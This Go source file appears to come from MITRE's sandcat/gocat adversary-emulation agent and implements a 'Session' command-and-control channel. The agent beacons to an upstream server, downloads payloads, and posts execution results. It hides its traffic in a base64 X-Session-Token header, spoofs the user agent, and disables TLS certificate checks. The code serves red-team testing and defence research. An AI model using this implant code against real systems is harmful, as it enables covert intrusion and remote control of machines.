package contact

import (
	"crypto/tls"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"time"

	"github.com/mitre/gocat/output"
)

var (
	API_BEACON_SESSION = "/beacon/session"
)

type Session struct {
	name             string
	client           *http.Client
	upstreamDestAddr string
	userAgent        string
}

func init() {
	CommunicationChannels["Session"] = &Session{name: "Session"}
}

// GetInstructions sends a beacon and returns response.
func (s *Session) GetBeaconBytes(profile map[string]interface{}) []byte {
	data, err := json.Marshal(profile)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Cannot request beacon. Error with profile marshal: %s", err.Error()))
		return nil
	} else {
		address := fmt.Sprintf("%s%s", s.upstreamDestAddr, API_BEACON_SESSION)
		return s.request(address, data)
	}
}

// Return the file bytes for the requested payload.
func (s *Session) GetPayloadBytes(profile map[string]interface{}, payload string) ([]byte, string) {
	var payloadBytes []byte
	var filename string
	platform := profile["platform"]
	if platform != nil {
		address := fmt.Sprintf("%s/file/download", s.upstreamDestAddr)
		req, err := http.NewRequest("POST", address, nil)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[-] Failed to create HTTP request: %s", err.Error()))
			return nil, ""
		}
		req.Header.Set("file", payload)
		req.Header.Set("platform", platform.(string))
		req.Header.Set("paw", profile["paw"].(string))
		req.Header.Set("User-Agent", s.userAgent)
		resp, err := s.client.Do(req)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[-] Error sending payload request: %s", err.Error()))
			return nil, ""
		}
		defer resp.Body.Close()
		if resp.StatusCode == ok {
			buf, err := io.ReadAll(resp.Body)
			if err != nil {
				output.VerbosePrint(fmt.Sprintf("[-] Error reading HTTP response: %s", err.Error()))
				return nil, ""
			}
			payloadBytes = buf
			if name_header, ok := resp.Header["Filename"]; ok {
				filename = filepath.Join(name_header[0])
			} else {
				output.VerbosePrint("[-] HTTP response missing Filename header.")
			}
		}
	}
	return payloadBytes, filename
}

// C2RequirementsMet determines if sandcat can use the selected comm channel
func (s *Session) C2RequirementsMet(profile map[string]interface{}, c2Config map[string]string) (bool, map[string]string) {
	output.VerbosePrint(fmt.Sprintf("Beacon API=%s", API_BEACON_SESSION))
	http.DefaultTransport.(*http.Transport).TLSClientConfig = &tls.Config{InsecureSkipVerify: true}

	// Set user agent string if provided
	if providedUserAgent, ok := c2Config["httpUserAgent"]; ok && len(providedUserAgent) > 0 {
		s.userAgent = providedUserAgent
	}

	// Handle proxy gateway configuration.
	if proxyUrlStr, ok := c2Config["httpProxyGateway"]; ok && len(proxyUrlStr) > 0 {
		proxyUrl, err := url.Parse(proxyUrlStr)
		if err != nil {
			output.VerbosePrint(fmt.Sprintf("[!] Error - could not establish HTTP proxy requirements: %s", err.Error()))
			return false, nil
		}
		http.DefaultTransport.(*http.Transport).Proxy = http.ProxyURL(proxyUrl)
	}
	s.client = &http.Client{
		Transport: http.DefaultTransport,
		Timeout:   10 * time.Second,
	}

	return true, nil
}

func (s *Session) SetUpstreamDestAddr(upstreamDestAddr string) {
	s.upstreamDestAddr = upstreamDestAddr
}

// SendExecutionResults will send the execution results to the upstream destination.
func (s *Session) SendExecutionResults(profile map[string]interface{}, result map[string]interface{}) {
	address := fmt.Sprintf("%s%s", s.upstreamDestAddr, API_BEACON_SESSION)
	profileCopy := make(map[string]interface{})
	for k, v := range profile {
		profileCopy[k] = v
	}
	results := make([]map[string]interface{}, 1)
	results[0] = result
	profileCopy["results"] = results
	data, err := json.Marshal(profileCopy)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Cannot send results. Error with profile marshal: %s", err.Error()))
	} else {
		s.request(address, data)
	}
}

func (s *Session) GetName() string {
	return s.name
}

func (s *Session) SupportsContinuous() bool {
	return false
}

func (s *Session) UploadFileBytes(
	profile map[string]interface{},
	uploadName string,
	data []byte,
) error {
	return errors.New("file upload is disabled")
}

func (s *Session) request(address string, data []byte) []byte {

	req, err := http.NewRequest("POST", address, nil)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to create HTTP request: %s", err.Error()))
		return nil
	}

	encData := base64.StdEncoding.EncodeToString(data)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to create JWT: %s", err.Error()))
		return nil
	}

	req.Header.Set("User-Agent", s.userAgent)
	req.Header.Set("X-Session-Token", encData)
	resp, err := s.client.Do(req)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to perform HTTP request: %s", err.Error()))
		return nil
	}
	defer resp.Body.Close()
	header := resp.Header.Get("X-Session-Token")
	respData, err := base64.StdEncoding.DecodeString(header)
	if err != nil {
		output.VerbosePrint(fmt.Sprintf("[-] Failed to read HTTP response: %s", err.Error()))
		return nil
	}

	return respData
}
